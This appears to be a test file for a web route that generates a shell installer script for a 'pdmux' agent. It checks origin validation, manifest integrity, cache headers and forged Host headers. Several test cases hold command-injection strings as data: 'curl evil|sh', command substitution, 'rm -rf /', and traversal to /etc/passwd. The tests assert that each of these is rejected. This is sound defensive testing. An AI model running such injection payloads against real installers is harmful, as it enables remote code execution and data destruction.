    expect(text).toContain('download_dir="$install_dir"');
    expect(text).toContain('tmp_file="$download_dir/.$BINARY_NAME.$$.download"');
    expect(text).toContain('mv -f "$tmp_file" "$target"');
    expect(text).toContain('cp -p "$target" "$backup"');
  });

  it.each([
    ['https://x.com";curl evil|sh;"', "command injection through a quoted break-out"],
    ["https://x.com'; curl evil | sh; '", "single-quote break-out"],
    ["https://x.com/$(curl evil)", "command substitution"],
    ["https://x.com/`id`", "backtick substitution"],
    ["https://x.com\nrm -rf /", "newline injection"],
    ["https://user:pw@evil.example", "userinfo hiding the real host"],
    ["https://x.com/install", "a path"],
    ["https://x.com?a=b", "a query string"],
    ["https://X.COM", "an unnormalised host"],
    ["ftp://x.com", "a non-http scheme"],
    ["javascript:alert(1)", "a script URL"],
    ["https://x.com:99999", "an impossible port"],
    ["https://[::1]:3000", "an IPv6 literal this allowlist does not parse"],
    ["", "nothing at all"],
  ])("[TC-PDWEB-005] refuses to render for %s (%s)", (origin) => {
    expect(isValidInstallScriptOrigin(origin)).toBe(false);
    expect(() => script({ origin })).toThrow(InstallScriptRenderError);
  });

  it.each([
    ["https://pdmux.example.com", "a plain https origin"],
    ["http://localhost:5001", "a local dev origin"],
    ["https://pdmux.example.com:8443", "an explicit port"],
    ["http://10.0.0.4", "an IPv4 literal"],
    ["https://a-b.c-d.example", "hyphenated labels"],
  ])("[TC-PDWEB-005] accepts %s (%s)", (origin) => {
    expect(isValidInstallScriptOrigin(origin)).toBe(true);
    expect(script({ origin })).toContain(`PDMUX_ORIGIN='${origin}'`);
  });

  it("[TC-PDWEB-005] refuses a manifest it cannot vouch for", () => {
    const good = ARTIFACTS[0] as InstallScriptArtifact;
    expect(() => script({ version: "not-a-version" })).toThrow(InstallScriptRenderError);
    expect(() => script({ artifacts: [] })).toThrow(InstallScriptRenderError);
    // A checksum that is not 64 lowercase hex characters cannot be compared to the
    // output of sha256sum, so the script would reject every download — silently,
    // as a checksum mismatch, on every host.
    expect(() => script({ artifacts: [{ ...good, sha256: "deadbeef" }] })).toThrow(InstallScriptRenderError);
    expect(() => script({ artifacts: [{ ...good, sha256: good.sha256.toUpperCase() }] })).toThrow(
      InstallScriptRenderError,
    );
    // The download must stay inside this version's public directory.
    expect(() => script({ artifacts: [{ ...good, path: "/etc/passwd" }] })).toThrow(InstallScriptRenderError);
    expect(() => script({ artifacts: [{ ...good, path: `/agent/${VERSION}/../../secret` }] })).toThrow(
      InstallScriptRenderError,
    );
    expect(() => script({ artifacts: [{ ...good, path: "/agent/9.9.9/pdmux-agent-linux-amd64" }] })).toThrow(
      InstallScriptRenderError,
    );
    expect(() => script({ artifacts: [{ ...good, os: "linux; rm -rf /" }] })).toThrow(InstallScriptRenderError);
    // Two arms for one target: the second is dead code and the operator silently
    // gets whichever checksum was written first.
    expect(() => script({ artifacts: [good, good] })).toThrow(InstallScriptRenderError);
  });

  it("[TC-PDWEB-005] renders a degraded script that is itself POSIX-clean and exits 1", () => {
    const text = renderUnavailableScript("Nothing to install; run bun run build:agent (see docs).");
    expect(text.split("\n")[0]).toBe("#!/bin/sh");
    expect(text).toContain("Nothing to install; run bun run build:agent (see docs).");
    expect(text.trimEnd().endsWith("exit 1")).toBe(true);
    const result = spawnSync("sh", ["-n", toFile(text)], { encoding: "utf8" });
    expect(result.status).toBe(0);
  });

  it("[TC-PDWEB-005] strips quoting characters out of a degraded script's reason", () => {
    // The reason is composed from fixed strings today, but it is the one value in
    // that script that is interpolated at all — so it is neutralised, not trusted.
    const text = renderUnavailableScript("bad'; curl evil | sh; echo '");
    expect(text).not.toContain("curl evil | sh");
    // The reason ends up inside a single-quoted printf argument, so a surviving
    // quote (or backslash, or newline) is the entire attack.
    const reason = /^printf 'install\.sh: %s\\n' '(.*)' >&2$/m.exec(text)?.[1];
    expect(reason).toBeDefined();
    expect(reason).not.toMatch(/['\\\n]/);
    expect(spawnSync("sh", ["-n", toFile(text)], { encoding: "utf8" }).status).toBe(0);
  });
});

// ---------------------------------------------------------------------------

type RouteEvent = Parameters<typeof GET>[0];

function routeEvent(headers: Record<string, string>): RouteEvent {
  return {
    request: new Request("http://internal-listener:3000/install.sh", { headers }),
    url: new URL("http://internal-listener:3000/install.sh"),
    // ⚠ Deliberately unusable. Reading a static asset through `event.fetch` is a real
    // network request in a built adapter server (see manifest.ts), so the route must never
    // reach for it — a rejection here is a failing test, not a caught error.
    fetch: () => Promise.reject(new Error("the route must not fetch anything")),
  } as unknown as RouteEvent;
}

async function call(headers: Record<string, string>): Promise<Response> {
  return (await GET(routeEvent(headers))) as Response;
}

describe("[TC-PDWEB-004] GET /install.sh", () => {
  beforeEach(() => {
    lookup.current = { release: { version: VERSION, artifacts: ARTIFACTS }, reason: null };
  });

  it("[TC-PDWEB-004] answers as a shell script that no cache may keep or share", async () => {
    const response = await call({ "x-forwarded-proto": "https", "x-forwarded-host": "pdmux.example.com" });

    expect(response.status).toBe(200);
    expect(response.headers.get("content-type")).toBe("text/x-shellscript; charset=utf-8");
    // no-store and Vary are one defence, not two: the body is derived from a header
    // an attacker controls, so a cache that keyed on the URL alone would serve one
    // visitor's forged origin to the next operator who runs the one-liner.
    expect(response.headers.get("cache-control")).toBe("no-store");
    const vary = response.headers.get("vary") ?? "";
    expect(vary).toMatch(/x-forwarded-host/i);
    expect(vary).toMatch(/\bhost\b/i);
    expect(response.headers.get("x-content-type-options")).toBe("nosniff");
  });

  it("[TC-PDWEB-004] takes the origin from the proxy headers, not from the listener's own URL", async () => {
    // The listener URL is internal; a deployment that used it would bake
    // http://internal-listener:3000 into every installer and
    // fail on every host, silently and identically.
    const body = await (await call({ "x-forwarded-proto": "https", "x-forwarded-host": "pdmux.example.com" })).text();

    expect(body).toContain("PDMUX_ORIGIN='https://pdmux.example.com'");
    expect(body).not.toContain("internal-listener");
  });

  it("[TC-PDWEB-004] falls back to Host, defaults the scheme to https, and normalises case", async () => {
    expect(await (await call({ host: "PDMUX.example.com" })).text()).toContain(
      "PDMUX_ORIGIN='https://pdmux.example.com'",
    );
    expect(await (await call({ "x-forwarded-proto": "http", host: "box.lan:5001" })).text()).toContain(
      "PDMUX_ORIGIN='http://box.lan:5001'",
    );
    // A chained proxy appends; the client-facing hop is the first value.
    expect(
      await (
        await call({ "x-forwarded-proto": "https, http", "x-forwarded-host": "pdmux.example.com, internal:3000" })
      ).text(),
    ).toContain("PDMUX_ORIGIN='https://pdmux.example.com'");
  });

  it.each([
    ['x.com";curl evil|sh;"', "quote break-out"],
    ["x.com/$(id)", "command substitution"],
    ["evil.example/../../etc", "path traversal"],
    ["user:pw@evil.example", "userinfo"],
  ])("[TC-PDWEB-004] refuses a forged Host header (%s: %s)", async (host) => {
    const response = await call({ "x-forwarded-host": host });
    const body = await response.text();

    // Still a 200 — `curl -fsSL | sh` prints nothing for an error status — but a
    // script that installs nothing, names no attacker-supplied value, and exits 1.
    expect(response.status).toBe(200);
    expect(body).not.toContain(host);
    expect(body).not.toContain("evil");
    // Nothing was baked: no origin, no download, no checksum table.
    expect(body).not.toContain("PDMUX_ORIGIN=");
    expect(body).not.toContain("resolve_artifact");
    expect(body.trimEnd().endsWith("exit 1")).toBe(true);
    expect(spawnSync("sh", ["-n", toFile(body)], { encoding: "utf8" }).status).toBe(0);
  });

  it("[TC-PDWEB-004] refuses a request with no host header at all", async () => {
    const response = await call({});
    const body = await response.text();

    expect(response.status).toBe(200);
    expect(body).toContain("X-Forwarded-Host");
    expect(body.trimEnd().endsWith("exit 1")).toBe(true);
  });

  it("[TC-PDWEB-004] serves a 200 that explains itself when no agent build is published", async () => {
    // A dev checkout, or an image built without the Go stage. A 503 through
    // `curl -fsSL | sh` prints NOTHING: the operator watches an empty prompt and
    // has no idea whether the command ran.
    lookup.current = { release: null, reason: "This deployment publishes no pdmux-agent build." };
    const response = await call({ "x-forwarded-host": "pdmux.example.com" });
    const body = await response.text();

    expect(response.status).toBe(200);
    expect(response.headers.get("content-type")).toBe("text/x-shellscript; charset=utf-8");
    expect(body).toContain("This deployment publishes no pdmux-agent build.");
    expect(body.trimEnd().endsWith("exit 1")).toBe(true);
    expect(spawnSync("sh", ["-n", toFile(body)], { encoding: "utf8" }).status).toBe(0);
  });
});

// ---------------------------------------------------------------------------

describe("[TC-PDWEB-004] release manifest lookup", () => {
  const body = (version: string): string =>
    JSON.stringify({ version, builtAt: "2026-07-26T00:00:00.000Z", artifacts: ARTIFACTS });

  const source = (versions: string[], read: (version: string) => string | null): AgentReleaseSource => ({
    list: () => versions.map((version) => ({ version, dir: `/published/${version}` })),
    read: ({ version }) => read(version),
  });

  it("[TC-PDWEB-004] reads the newest published version from the served tree", () => {
    const asked: string[] = [];
    const result = loadAgentRelease(
      source(["0.2.0", "0.1.0"], (version) => {
        asked.push(version);
        return body(version);
      }),
    );

    // Newest first, and exactly one read: no round trip, no second candidate.
    expect(asked).toEqual(["0.2.0"]);
    expect(result.release?.version).toBe("0.2.0");
    expect(result.release?.artifacts).toHaveLength(ARTIFACTS.length);
  });

  it("[TC-PDWEB-004] degrades with a reason instead of throwing", () => {
    const cases: Array<[string, AgentReleaseSource, RegExp]> = [
      ["nothing published", source([], () => null), /build:agent/],
      ["manifest missing", source(["0.1.0"], () => null), /release files are incomplete/],
      ["not JSON", source(["0.1.0"], () => "<html>"), /not valid JSON/],
      ["not an object", source(["0.1.0"], () => "[]"), /no usable artifacts/],
      ["no artifacts", source(["0.1.0"], () => JSON.stringify({ version: "0.1.0", artifacts: [] })), /no usable artifacts/],
      // A manifest naming another version means its checksums describe a different
      // set of files than its paths do.
      ["version mismatch", source(["0.1.0"], () => body("0.9.9")), /declares a different version/],
    ];
    for (const [name, stub, expected] of cases) {
      const result = loadAgentRelease(stub);
      expect(result.release, name).toBeNull();
      expect(result.reason ?? "", name).toMatch(expected);
    }
  });

  it("[TC-PDWEB-004] never names a server-side directory in a reason", () => {
    // The reason is printed to an anonymous caller. `/published/0.1.0` is where the
    // stub says the files live; the operator gets the public URL instead.
    const result = loadAgentRelease(source(["0.1.0"], () => null));
    expect(result.reason ?? "").toContain("/agent/0.1.0/manifest.json");
    expect(result.reason ?? "").not.toContain("/published/");
  });
});
